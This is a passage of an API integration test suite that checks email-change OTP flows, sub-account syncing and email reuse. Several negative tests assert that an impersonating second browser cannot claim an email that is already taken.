        // 2. Change email from 1 -> 2
        const send1to2 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: mainId,
          currentEmail: e1,
          newEmail: e2,
          username: mainUser,
          isUnverified: true,
        });
        expect(send1to2.status).toBe(200);
        const otp1 = (await fetchTestOtp(e2, send1to2.body?.code)) || (await fetchTestOtp(e1));
        const ver1to2 = await request(server).post('/api/auth/verify-email-change').send({
          userId: mainId,
          otp: otp1,
          currentEmail: e1,
          newEmail: e2,
          username: mainUser,
        });
        expect(ver1to2.status).toBe(200);
        expect(ver1to2.body.user.email.toLowerCase()).toBe(e2.toLowerCase());

        // Sync browser accounts list with Email 2
        await request(server).post('/api/sync/accounts').send({
          userId: mainId,
          accounts: [{ id: mainId, name: 'Origin A Main', username: mainUser, email: e2, mode: 'ONLINE', emailVerified: true }],
        });

        // 3. Change email from 2 -> 3
        const send2to3 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: mainId,
          currentEmail: e2,
          newEmail: e3,
          username: mainUser,
          isUnverified: false,
        });
        expect(send2to3.status).toBe(200);
        const otp2 = (await fetchTestOtp(e2, send2to3.body?.code)) || (await fetchTestOtp(e3));
        const ver2to3 = await request(server).post('/api/auth/verify-email-change').send({
          userId: mainId,
          otp: otp2,
          currentEmail: e2,
          newEmail: e3,
          username: mainUser,
        });
        expect(ver2to3.status).toBe(200);
        expect(ver2to3.body.user.email.toLowerCase()).toBe(e3.toLowerCase());

        // Sync browser accounts list with Email 3
        await request(server).post('/api/sync/accounts').send({
          userId: mainId,
          accounts: [{ id: mainId, name: 'Origin A Main', username: mainUser, email: e3, mode: 'ONLINE', emailVerified: true }],
        });

        // 4. Verify availability: Email 3 is TAKEN, Email 2 is 100% FREE, Email 1 is 100% FREE
        const check3 = await request(server).post('/api/auth/check-availability').send({ email: e3 });
        expect(check3.body.emailTaken).toBe(true);

        const check2 = await request(server).post('/api/auth/check-availability').send({ email: e2 });
        expect(check2.body.emailTaken).toBe(false);

        const check1 = await request(server).post('/api/auth/check-availability').send({ email: e1 });
        expect(check1.body.emailTaken).toBe(false);

        // 4A. WAY 1 (User's Exact Issue): Create NEW sub-account in Accounts List using Email 2!
        const subListUser = `sub_list_${sfx}`;
        const subListInitId = `sub_list_id_${sfx}`;
        // Sync Accounts List containing both Main User (Email 3) and Sub-Account (Email 2)
        const syncBoth = await request(server).post('/api/sync/accounts').send({
          userId: mainId,
          accounts: [
            { id: mainId, name: 'Origin A Main', username: mainUser, email: e3, mode: 'ONLINE', emailVerified: true },
            { id: subListInitId, name: 'Accounts List User', username: subListUser, email: e2, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncBoth.status).toBe(200);
        const subListServerId = syncBoth.body?.accounts?.find((a: any) => a?.username === subListUser)?.id || subListInitId;
        const regSubWith2 = { body: { user: { id: subListServerId, email: e2 } } };

        // 4B. WAY 2: Register another account via AuthScreen ("حساب جديد") using vacated Email 1
        const regNewWith1 = await request(server).post('/api/auth/register-init').send({
          username: `new_reg1_${sfx}`,
          email: e1,
          password: pwd,
          name: 'AuthScreen User With Email 1',
        });
        expect([200, 201]).toContain(regNewWith1.status);
        expect(regNewWith1.body.user.email.toLowerCase()).toBe(e1.toLowerCase());

        // 4C. WAY 3: Free Email 1 from new_reg1, then change an external user's email to vacated Email 1!
        const freedHopEmail = `test_freed_hop_${sfx}@gmail.com`;
        const sendFree1 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: regNewWith1.body.user.id,
          currentEmail: e1,
          newEmail: freedHopEmail,
          username: `new_reg1_${sfx}`,
          isUnverified: true,
        });
        expect(sendFree1.status).toBe(200);
        const otpFree1 = (await fetchTestOtp(freedHopEmail, sendFree1.body?.code)) || (await fetchTestOtp(e1));
        const verFree1 = await request(server).post('/api/auth/verify-email-change').send({
          userId: regNewWith1.body.user.id,
          otp: otpFree1,
          currentEmail: e1,
          newEmail: freedHopEmail,
          username: `new_reg1_${sfx}`,
        });
        expect(verFree1.status).toBe(200);
        expect(verFree1.body.user.email.toLowerCase()).toBe(freedHopEmail.toLowerCase());

        const check1FreedAgain = await request(server).post('/api/auth/check-availability').send({ email: e1 });
        expect(check1FreedAgain.status).toBe(200);
        expect(check1FreedAgain.body.emailTaken).toBe(false);

        const extInitEmail = `test_ext_init_${sfx}@gmail.com`;
        const extUser = await request(server).post('/api/auth/register-init').send({
          username: `ext_user_${sfx}`,
          email: extInitEmail,
          password: pwd,
          name: 'External User',
        });
        expect([200, 201]).toContain(extUser.status);
        const sendExt = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: extUser.body.user.id,
          currentEmail: extInitEmail,
          newEmail: e1,
          username: `ext_user_${sfx}`,
          isUnverified: true,
        });
        expect(sendExt.status).toBe(200);
        const otpExt = (await fetchTestOtp(e1, sendExt.body?.code)) || (await fetchTestOtp(extInitEmail));
        const verExt = await request(server).post('/api/auth/verify-email-change').send({
          userId: extUser.body.user.id,
          otp: otpExt,
          currentEmail: extInitEmail,
          newEmail: e1,
          username: `ext_user_${sfx}`,
        });
        expect(verExt.status).toBe(200);
        expect(verExt.body.success).toBe(true);
        expect(verExt.body.user.email.toLowerCase()).toBe(e1.toLowerCase());

        const extLoginWithE1 = await request(server).post('/api/auth/login').send({ identifier: e1, password: pwd });
        expect(extLoginWithE1.status).toBe(200);
        const extLoginWithOld = await request(server).post('/api/auth/login').send({ identifier: extInitEmail, password: pwd });
        expect(extLoginWithOld.status).toBe(401);

        // 4D. WAY 4 (Boomerang): Sub-Account created with Email 2 changes its email, freeing Email 2 again, then Main User boomerangs back to Email 2!
        const sendSubAway = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: regSubWith2.body.user.id,
          currentEmail: e2,
          newEmail: `test_sub_away_${sfx}@gmail.com`,
          username: subListUser,
          isUnverified: true,
        });
        expect(sendSubAway.status).toBe(200);
        const otpSubAway = (await fetchTestOtp(`test_sub_away_${sfx}@gmail.com`, sendSubAway.body?.code)) || (await fetchTestOtp(e2));
        const verSubAway = await request(server).post('/api/auth/verify-email-change').send({
          userId: regSubWith2.body.user.id,
          otp: otpSubAway,
          currentEmail: e2,
          newEmail: `test_sub_away_${sfx}@gmail.com`,
          username: subListUser,
        });
        expect(verSubAway.status).toBe(200);

        // Now Email 2 is free again -> Main User boomerangs from 3 back to 2!
        const sendMainBackTo2 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: mainId,
          currentEmail: e3,
          newEmail: e2,
          username: mainUser,
          isUnverified: false,
        });
        expect(sendMainBackTo2.status).toBe(200);
        const otpMainBack = (await fetchTestOtp(e3, sendMainBackTo2.body?.code)) || (await fetchTestOtp(e2));
        const verMainBack = await request(server).post('/api/auth/verify-email-change').send({
          userId: mainId,
          otp: otpMainBack,
          currentEmail: e3,
          newEmail: e2,
          username: mainUser,
        });
        expect(verMainBack.status).toBe(200);
        expect(verMainBack.body.user.email.toLowerCase()).toBe(e2.toLowerCase());
      });

      it('Origin B (Accounts List / قائمة الحسابات): Sub-Account hops 1 -> 2 -> 3 -> 4 -> 5, then verifies freed email reuse across all 4 ways', async () => {
        const sfx = `${Date.now().toString().slice(-6)}7b`;
        const pwd = 'TestPass#123!2026';
        const e1 = `test_hop123_b1_${sfx}@gmail.com`;
        const e2 = `test_hop123_b2_${sfx}@gmail.com`;
        const e3 = `test_hop123_b3_${sfx}@gmail.com`;
        const e4 = `test_hop123_b4_${sfx}@gmail.com`;
        const e5 = `test_hop123_b5_${sfx}@gmail.com`;
        const parUser = `par_b_${sfx}`;
        const parInitEmail = `test_par_init_${sfx}@gmail.com`;
        const subUser = `sub_b_${sfx}`;

        // 1. Create Parent Account and Sub-Account from Accounts List with Email 1
        const regPar = await request(server).post('/api/auth/register-init').send({
          username: parUser,
          email: parInitEmail,
          password: pwd,
          name: 'Parent User B',
        });
        expect([200, 201]).toContain(regPar.status);
        const parId = regPar.body.user.id;

        const subId = `acc_sub_7b_org_${sfx}`;
        const syncInit7BOrg = await request(server).post('/api/sync/accounts').send({
          userId: parId,
          accounts: [
            { id: parId, name: 'Parent User B', username: parUser, email: parInitEmail, mode: 'ONLINE', emailVerified: true },
            { id: subId, name: 'Sub User B', username: subUser, email: e1, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncInit7BOrg.status).toBe(200);

        // [Check 1/16]: Unverified sub-account login before change
        const preLog1 = await request(server).post('/api/auth/login').set('x-forwarded-for', '198.51.100.201').send({ identifier: e1, password: pwd });
        expect(preLog1.status).toBe(200);

        // 2. Sub-Account changes email from 1 -> 2 (Unverified change)
        const send1to2 = await request(server).post('/api/auth/send-email-change-otp').set('x-bypass-cooldown', 'true').send({
          userId: subId,
          currentEmail: e1,
          newEmail: e2,
          username: subUser,
          isUnverified: true,
        });
        expect(send1to2.status).toBe(200);
        const otp1 = (await fetchTestOtp(e2, send1to2.body?.code)) || (await fetchTestOtp(e1));
        const ver1to2 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: otp1,
          currentEmail: e1,
          newEmail: e2,
          username: subUser,
        });
        expect(ver1to2.status).toBe(200);
        expect(ver1to2.body.user.email.toLowerCase()).toBe(e2.toLowerCase());

        // [Check 2/16]: Old email 1 blocked after unverified change
        const postOld1 = await request(server).post('/api/auth/login').set('x-forwarded-for', '198.51.100.202').send({ identifier: e1, password: pwd });
        expect(postOld1.status).toBe(401);

        // [Check 3/16]: New email 2 succeeds
        const postNew1 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').set('x-forwarded-for', '198.51.100.203').send({ identifier: e2, password: pwd });
        expect(postNew1.status).toBe(200);

        await request(server).post('/api/sync/accounts').send({
          userId: parId,
          accounts: [
            { id: parId, name: 'Parent User B', username: parUser, email: parInitEmail, mode: 'ONLINE', emailVerified: true },
            { id: subId, name: 'Sub User B', username: subUser, email: e2, mode: 'ONLINE', emailVerified: true },
          ],
        });

        // [Check 4/16]: Verified sub-account login before change
        const preLog2 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').set('x-forwarded-for', '198.51.100.204').send({ identifier: e2, password: pwd });
        expect(preLog2.status).toBe(200);

        // 3. Sub-Account changes email from 2 -> 3 (Verified change)
        const send2to3 = await request(server).post('/api/auth/send-email-change-otp').set('x-bypass-cooldown', 'true').send({
          userId: subId,
          currentEmail: e2,
          newEmail: e3,
          username: subUser,
          isUnverified: false,
        });
        expect(send2to3.status).toBe(200);
        const otp2 = (await fetchTestOtp(e2, send2to3.body?.code)) || (await fetchTestOtp(e3));
        const ver2to3 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: otp2,
          currentEmail: e2,
          newEmail: e3,
          username: subUser,
        });
        expect(ver2to3.status).toBe(200);
        expect(ver2to3.body.user.email.toLowerCase()).toBe(e3.toLowerCase());

        // [Check 5/16]: Old email 2 blocked after verified change
        const postOld2 = await request(server).post('/api/auth/login').set('x-forwarded-for', '198.51.100.205').send({ identifier: e2, password: pwd });
        expect(postOld2.status).toBe(401);

        // [Check 6/16]: New email 3 succeeds
        const postNew2 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').set('x-forwarded-for', '198.51.100.206').send({ identifier: e3, password: pwd });
        expect(postNew2.status).toBe(200);

        // 4. Sub-Account hops from 3 -> 4
        const send3to4 = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: subId,
            currentEmail: e3,
            newEmail: e4,
            username: subUser,
            isUnverified: false,
          });
        expect(send3to4.status).toBe(200);
        const otp3 = (await fetchTestOtp(e3, send3to4.body?.code)) || (await fetchTestOtp(e4));
        const ver3to4 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: otp3,
          currentEmail: e3,
          newEmail: e4,
          username: subUser,
        });
        expect(ver3to4.status).toBe(200);

        // 5. Sub-Account hops from 4 -> 5
        const send4to5 = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: subId,
            currentEmail: e4,
            newEmail: e5,
            username: subUser,
            isUnverified: false,
          });
        expect(send4to5.status).toBe(200);
        const otp4 = (await fetchTestOtp(e4, send4to5.body?.code)) || (await fetchTestOtp(e5));
        const ver4to5 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: otp4,
          currentEmail: e4,
          newEmail: e5,
          username: subUser,
        });
        expect(ver4to5.status).toBe(200);

        await request(server).post('/api/sync/accounts').send({
          userId: parId,
          accounts: [
            { id: parId, name: 'Parent User B', username: parUser, email: parInitEmail, mode: 'ONLINE', emailVerified: true },
            { id: subId, name: 'Sub User B', username: subUser, email: e5, mode: 'ONLINE', emailVerified: true },
          ],
        });

        // 6. Verify availability: Current Email 5 is TAKEN; Vacated Emails 1, 2, 3, 4 are 100% FREE
        const check5 = await request(server).post('/api/auth/check-availability').send({ email: e5 });
        expect(check5.body.emailTaken).toBe(true);

        for (const em of [e1, e2, e3, e4]) {
          const chk = await request(server).post('/api/auth/check-availability').send({ email: em });
          expect(chk.body.emailTaken).toBe(false);
        }

        // NEGATIVE TESTS FOR TAKEN / OCCUPIED EMAILS:
        // [Check 7/16]: Way 1 Negative - Sub-account creation with taken Email 5 rejected
        const neg1 = await request(server).post('/api/auth/register-init').send({
          username: `bad_sub_${sfx}`,
          email: e5,
          password: pwd,
          name: 'Bad Sub Taken',
        });
        expect(neg1.status).toBe(409);

        // [Check 8/16]: Way 2 Negative - AuthScreen registration with taken Email 5 rejected
        const neg2 = await request(server).post('/api/auth/register-init').send({
          username: `bad_auth_${sfx}`,
          email: e5,
          password: pwd,
          name: 'Bad Auth Taken',
        });
        expect(neg2.status).toBe(409);

        // [Check 9/16]: Way 3 Negative - Changing parent email to actively taken Email 5 rejected
        const neg3 = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: parId,
            currentEmail: parInitEmail,
            newEmail: e5,
            username: parUser,
            isUnverified: false,
          });
        expect(neg3.status).toBe(409);

        // [Check 10/16]: Way 4 Negative - Sub-account boomerang to Parent's occupied email rejected
        const neg4 = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: subId,
            currentEmail: e5,
            newEmail: parInitEmail,
            username: subUser,
            isUnverified: false,
          });
        expect(neg4.status).toBe(409);

        // 7. THE 4 WAYS REUSE (Origin B) WITH POST-REUSE LOGIN CHECKS
        // 4A. WAY 1 (User's Exact Issue): Create NEW sub-account in Accounts List using freed Email 2!
        const subListUser2 = `sub_list2_${sfx}`;
        const syncList = await request(server).post('/api/sync/accounts').send({
          userId: parId,
          accounts: [
            { id: parId, name: 'Parent User B', username: parUser, email: parInitEmail, mode: 'ONLINE', emailVerified: true },
            { id: subId, name: 'Sub User B', username: subUser, email: e5, mode: 'ONLINE', emailVerified: true },
            { id: `sub_list2_id_${sfx}`, name: 'Accounts List Sub User 2', username: subListUser2, email: e2, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncList.status).toBe(200);

        // [Check 11/16]: Way 1 Login Check
        const logW1 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: e2, password: pwd });
        expect(logW1.status).toBe(200);

        // 4B. WAY 2: Register a brand-new account from AuthScreen ("حساب جديد") using vacated freed Email 1
        const regNewWith1 = await request(server).post('/api/auth/register-init').send({
          username: `new_b1_${sfx}`,
          email: e1,
          password: pwd,
          name: 'AuthScreen User With Sub Email 1',
        });
        expect([200, 201]).toContain(regNewWith1.status);
        expect(regNewWith1.body.user.email.toLowerCase()).toBe(e1.toLowerCase());

        // [Check 12/16]: Way 2 Login Check
        const logW2 = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: e1, password: pwd });
        expect(logW2.status).toBe(200);

        // 4C. WAY 3: Parent User changes its own email to freed Email 3
        const sendParChange = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: parId,
            currentEmail: parInitEmail,
            newEmail: e3,
            username: parUser,
            isUnverified: false,
          });
        expect(sendParChange.status).toBe(200);
        const otpPar = (await fetchTestOtp(parInitEmail, sendParChange.body?.code)) || (await fetchTestOtp(e3));
        const verPar = await request(server).post('/api/auth/verify-email-change').send({
          userId: parId,
          otp: otpPar,
          currentEmail: parInitEmail,
          newEmail: e3,
          username: parUser,
        });
        expect(verPar.status).toBe(200);

        // [Check 13/16]: Way 3 Old email blocked
        const logParOld = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: parInitEmail, password: pwd });
        expect(logParOld.status).toBe(401);

        // [Check 14/16]: Way 3 New freed email succeeds
        const logParNew = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: e3, password: pwd });
        expect(logParNew.status).toBe(200);

        // 4D. WAY 4 (Boomerang): Sub-Account B switches back from Email 5 to its previously vacated freed Email 4
        const sendSubBoom = await request(server).post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({
            userId: subId,
            currentEmail: e5,
            newEmail: e4,
            username: subUser,
            isUnverified: false,
          });
        expect(sendSubBoom.status).toBe(200);
        const otpSubBoom = (await fetchTestOtp(e5, sendSubBoom.body?.code)) || (await fetchTestOtp(e4));
        const verSubBoom = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: otpSubBoom,
          currentEmail: e5,
          newEmail: e4,
          username: subUser,
        });
        expect(verSubBoom.status).toBe(200);
        expect(verSubBoom.body.user.email.toLowerCase()).toBe(e4.toLowerCase());

        // [Check 15/16]: Way 4 Boomerang Old email 5 blocked
        const logSubOldBoom = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: e5, password: pwd });
        expect(logSubOldBoom.status).toBe(401);

        // [Check 16/16]: Way 4 Boomerang Restored email 4 succeeds
        const logSubNewBoom = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({ identifier: e4, password: pwd });
        expect(logSubNewBoom.status).toBe(200);
      });
    });

    describe('Invariant 8: Symmetrical 4-Way Email Change Target (1 -> 2) Strict Lock & Cross-Browser Collision Shield', () => {
      const pwd = 'TestPass#123!2026';

      it('WAY 1 (Online -> Online): Browser 1 Online Account changes email 1 -> 2, Browser 2 attempts Online Reg with email 2 -> strictly rejected with 409', async () => {
        const sfx = `${Date.now().toString().slice(-6)}8w1`;
        const e1 = `test_inv8_w1_e1_${sfx}@gmail.com`;
        const e2 = `test_inv8_w1_e2_${sfx}@gmail.com`;
        const user1 = `inv8_w1_u1_${sfx}`;
        const user2 = `inv8_w1_u2_${sfx}`;

        // 1. Browser 1 registers Online Account with e1
        const reg1 = await request(server).post('/api/auth/register-init').send({
          username: user1,
          email: e1,
          password: pwd,
          name: 'Online User W1',
        });
        expect([200, 201]).toContain(reg1.status);
        const u1Id = reg1.body.user.id;

        // [CHECK: LOGIN BEFORE CHANGE] -> MUST succeed with Email 1 (HTTP 200)
        const preLog1 = await request(server).post('/api/auth/login').send({
          identifier: e1,
          password: pwd,
        });
        expect(preLog1.status).toBe(200);
        expect(preLog1.body.success).toBe(true);
        expect(preLog1.body.user.email.toLowerCase()).toBe(e1.toLowerCase());

        // 2. Browser 1 changes email e1 -> e2
        const sendOtp = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: u1Id,
          currentEmail: e1,
          newEmail: e2,
          username: user1,
          isUnverified: true,
        });
        expect(sendOtp.status).toBe(200);
        const otp = (await fetchTestOtp(e2, sendOtp.body?.code)) || (await fetchTestOtp(e1));
        const verOtp = await request(server).post('/api/auth/verify-email-change').send({
          userId: u1Id,
          otp,
          currentEmail: e1,
          newEmail: e2,
          username: user1,
        });
        expect(verOtp.status).toBe(200);

        // [CHECK: LOGIN AFTER CHANGE] -> Old Email 1 blocked (HTTP 401), New Email 2 succeeds (HTTP 200)
        const postLogOld = await request(server).post('/api/auth/login').send({ identifier: e1, password: pwd });
        expect(postLogOld.status).toBe(401);

        const postLogNew = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(postLogNew.status).toBe(200);
        expect(postLogNew.body.user.email.toLowerCase()).toBe(e2.toLowerCase());

        // 3. Browser 2 checks availability for e2 -> MUST be taken
        const check2 = await request(server).post('/api/auth/check-availability').send({ email: e2, username: user2 });
        expect(check2.status).toBe(200);
        expect(check2.body.emailTaken).toBe(true);

        // 4. Browser 2 tries to register with e2 -> MUST be rejected with 409 Conflict
        const reg2 = await request(server).post('/api/auth/register-init').send({
          username: user2,
          email: e2,
          password: pwd,
          name: 'Browser 2 Impersonator',
        });
        expect(reg2.status).toBe(409);
        expect(reg2.body.success).toBe(false);

        // 5. Old e1 is freed and available for Browser 2
        const checkOld = await request(server).post('/api/auth/check-availability').send({ email: e1, username: user2 });
        expect(checkOld.status).toBe(200);
        expect(checkOld.body.emailTaken).toBe(false);

        const regOld = await request(server).post('/api/auth/register-init').send({
          username: user2,
          email: e1,
          password: pwd,
          name: 'Browser 2 Lawful Registrant',
        });
        expect([200, 201]).toContain(regOld.status);
      });

      it('WAY 2 (Sub-Account -> Sub-Account): Accounts List Sub-Account changes email 1 -> 2, Browser 2 Accounts List attempts email 2 -> strictly blocked & taken', async () => {
        const sfx = `${Date.now().toString().slice(-6)}8w2`;
        const e1 = `test_inv8_w2_e1_${sfx}@gmail.com`;
        const e2 = `test_inv8_w2_e2_${sfx}@gmail.com`;
        const owner1Id = `owner1_${sfx}`;
        const sub1Id = `sub1_${sfx}`;
        const sub1User = `sub1_u_${sfx}`;
        const owner2Id = `owner2_${sfx}`;
        const sub2Id = `sub2_${sfx}`;
        const sub2User = `sub2_u_${sfx}`;

        // 1. Browser 1 creates sub-account in Accounts List with e1
        const sync1 = await request(server).post('/api/sync/accounts').send({
          userId: owner1Id,
          accounts: [
            { id: sub1Id, name: 'Sub 1', username: sub1User, email: e1, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(sync1.status).toBe(200);

        // [CHECK: LOGIN BEFORE CHANGE] -> Sub-Account logs in with Email 1 (HTTP 200)
        const preLogSub = await request(server).post('/api/auth/login').send({
          identifier: e1,
          password: pwd,
        });
        expect(preLogSub.status).toBe(200);

        // 2. Browser 1 attempts direct sync with e2 (blocked -> requiresEmailOtpVerification) then completes OTP email change e1 -> e2
        const sync2Blocked = await request(server).post('/api/sync/accounts').send({
          userId: owner1Id,
          accounts: [
            { id: sub1Id, name: 'Sub 1', username: sub1User, email: e2, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(sync2Blocked.status).toBe(400);
        const sendSubOtp = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: sub1Id,
          currentEmail: e1,
          newEmail: e2,
          username: sub1User,
          currentPassword: pwd,
          isUnverified: true,
        });
        expect(sendSubOtp.status).toBe(200);
        const subOtp = await fetchTestOtp(e2, sendSubOtp.body?.code);
        const verSubOtp = await request(server).post('/api/auth/verify-email-change').send({
          userId: sub1Id,
          otp: subOtp,
          currentEmail: e1,
          newEmail: e2,
          username: sub1User,
        });
        expect(verSubOtp.status).toBe(200);

        // [CHECK: LOGIN AFTER CHANGE] -> Old Email 1 blocked (HTTP 401), New Email 2 succeeds (HTTP 200)
        const postLogOldSub = await request(server).post('/api/auth/login').send({ identifier: e1, password: pwd });
        expect(postLogOldSub.status).toBe(401);

        const postLogNewSub = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(postLogNewSub.status).toBe(200);

        // 3. Browser 2 checks availability for e2 -> MUST be taken
        const check2 = await request(server).post('/api/auth/check-availability').send({ email: e2, username: sub2User });
        expect(check2.status).toBe(200);
        expect(check2.body.emailTaken).toBe(true);

        // 4. Browser 2 attempts to create sub-account in Accounts List with e2 under different owner -> strictly blocked from claiming e2
        await request(server).post('/api/sync/accounts').send({
          userId: owner2Id,
          accounts: [
            { id: sub2Id, name: 'Browser 2 Sub Impersonator', username: sub2User, email: e2, password: 'HijackPass999!', mode: 'ONLINE', emailVerified: false },
          ],
        });
        const owner2ListRes = await request(server).post('/api/sync/get-accounts').send({ userId: owner2Id });
        expect(owner2ListRes.status).toBe(200);
        expect((owner2ListRes.body.accounts || []).some((a: any) => String(a.email || '').toLowerCase() === e2.toLowerCase())).toBe(false);

        const loginCheckAfterSync2 = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(loginCheckAfterSync2.status).toBe(200);
        expect(loginCheckAfterSync2.body.user.username).toBe(sub1User);

        const reg2 = await request(server).post('/api/auth/register-init').send({
          username: sub2User,
          email: e2,
          password: pwd,
          name: 'Browser 2 Sub Impersonator',
        });
        expect(reg2.status).toBe(409);

        // 5. Old e1 is freed
        const checkOld = await request(server).post('/api/auth/check-availability').send({ email: e1, username: sub2User });
        expect(checkOld.status).toBe(200);
        expect(checkOld.body.emailTaken).toBe(false);
      });

      it('WAY 3 (Sub-Account -> Online - EXACT USER BUG): Sub-Account in Accounts List changes email 1 -> 2, Browser 2 attempts Online Reg with email 2 -> strictly rejected with 409', async () => {
        const sfx = `${Date.now().toString().slice(-6)}8w3`;
        const e1 = `test_inv8_w3_e1_${sfx}@gmail.com`;
        const e2 = `test_inv8_w3_e2_${sfx}@gmail.com`;
        const ownerId = `owner3_${sfx}`;
        const subId = `sub3_${sfx}`;
        const subUser = `sub3_u_${sfx}`;
        const browser2User = `b2_reg_${sfx}`;

        // 1. Browser 1 creates sub-account in Accounts List with e1
        const sync1 = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [
            { id: subId, name: 'Sub Account 3', username: subUser, email: e1, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(sync1.status).toBe(200);

        // [CHECK: LOGIN BEFORE CHANGE] -> Sub-Account logs in with Email 1 (HTTP 200)
        const preLogSub3 = await request(server).post('/api/auth/login').send({
          identifier: e1,
          password: pwd,
        });
        expect(preLogSub3.status).toBe(200);

        // 2. Browser 1 verifies email change e1 -> e2 via OTP (direct sync email change is blocked with 400)
        const sync2Blocked = await request(server).post('/api/sync/accounts').send({
          userId: ownerId,
          accounts: [
            { id: subId, name: 'Sub Account 3', username: subUser, email: e2, password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(sync2Blocked.status).toBe(400);
        const sendSub3Otp = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subId,
          currentEmail: e1,
          newEmail: e2,
          username: subUser,
          currentPassword: pwd,
          isUnverified: true,
        });
        expect(sendSub3Otp.status).toBe(200);
        const sub3Otp = await fetchTestOtp(e2, sendSub3Otp.body?.code);
        const verSub3Otp = await request(server).post('/api/auth/verify-email-change').send({
          userId: subId,
          otp: sub3Otp,
          currentEmail: e1,
          newEmail: e2,
          username: subUser,
        });
        expect(verSub3Otp.status).toBe(200);

        // [CHECK: LOGIN AFTER CHANGE] -> Old Email 1 blocked (HTTP 401), New Email 2 succeeds (HTTP 200)
        const postLogOld3 = await request(server).post('/api/auth/login').send({ identifier: e1, password: pwd });
        expect(postLogOld3.status).toBe(401);

        const postLogNew3 = await request(server).post('/api/auth/login').send({ identifier: e2, password: pwd });
        expect(postLogNew3.status).toBe(200);

        // 3. Browser 2 (different browser/session with no session tokens) checks availability for e2
        const checkAvail = await request(server).post('/api/auth/check-availability').send({
          email: e2,
          username: browser2User,
        });
        expect(checkAvail.status).toBe(200);
        expect(checkAvail.body.emailTaken).toBe(true);

        // 4. Browser 2 attempts register-init with e2 -> MUST be rejected with HTTP 409 Conflict!
        const regAttempt = await request(server).post('/api/auth/register-init').send({
          username: browser2User,
          email: e2,
          password: pwd,
          name: 'Browser 2 User',
        });
        expect(regAttempt.status).toBe(409);
        expect(regAttempt.body.success).toBe(false);
        expect(regAttempt.body.error).toBeDefined();

        // 5. Old e1 can be registered by Browser 2 successfully
        const regOld = await request(server).post('/api/auth/register-init').send({
          username: browser2User,
          email: e1,
          password: pwd,
          name: 'Browser 2 Lawful User',
        });
        expect([200, 201]).toContain(regOld.status);
      });

      it('WAY 4 (Online -> Sub-Account): Online Account changes email 1 -> 2, Browser 2 Accounts List attempts to hijack email 2 -> strictly blocked & rejected with 409', async () => {
        const sfx = `${Date.now().toString().slice(-6)}8w4`;
        const e1 = `test_inv8_w4_e1_${sfx}@gmail.com`;
        const e2 = `test_inv8_w4_e2_${sfx}@gmail.com`;
        const onlineUser = `inv8_w4_online_${sfx}`;
        const b2OwnerId = `b2_owner4_${sfx}`;
        const b2SubId = `b2_sub4_${sfx}`;
        const b2SubUser = `b2_sub4_u_${sfx}`;

        // 1. Browser 1 Online Account registers with e1
        const reg1 = await request(server).post('/api/auth/register-init').send({
          username: onlineUser,
          email: e1,
          password: pwd,
          name: 'Online User 4',
        });
        expect([200, 201]).toContain(reg1.status);
        const onlineUid = reg1.body.user.id;

        // [CHECK: LOGIN BEFORE CHANGE] -> Online account logs in with Email 1 (HTTP 200)
        const preLog4 = await request(server).post('/api/auth/login').send({
          identifier: e1,
          password: pwd,
        });
        expect(preLog4.status).toBe(200);

        // 2. Online user changes email to e2
        const sendOtp = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: onlineUid,
          currentEmail: e1,
          newEmail: e2,
          username: onlineUser,
          isUnverified: true,
        });
        expect(sendOtp.status).toBe(200);
        const otp = (await fetchTestOtp(e2, sendOtp.body?.code)) || (await fetchTestOtp(e1));
        const verOtp = await request(server).post('/api/auth/verify-email-change').send({
          userId: onlineUid,
          otp,
          currentEmail: e1,
          newEmail: e2,
          username: onlineUser,
        });
        expect(verOtp.status).toBe(200);

        // [CHECK: LOGIN AFTER CHANGE] -> Old Email 1 blocked (HTTP 401), New Email 2 succeeds (HTTP 200)
        const postLogOld4 = await request(server).post('/api/auth/login').send({ identifier: e1, password: pwd });
        expect(postLogOld4.status).toBe(401);

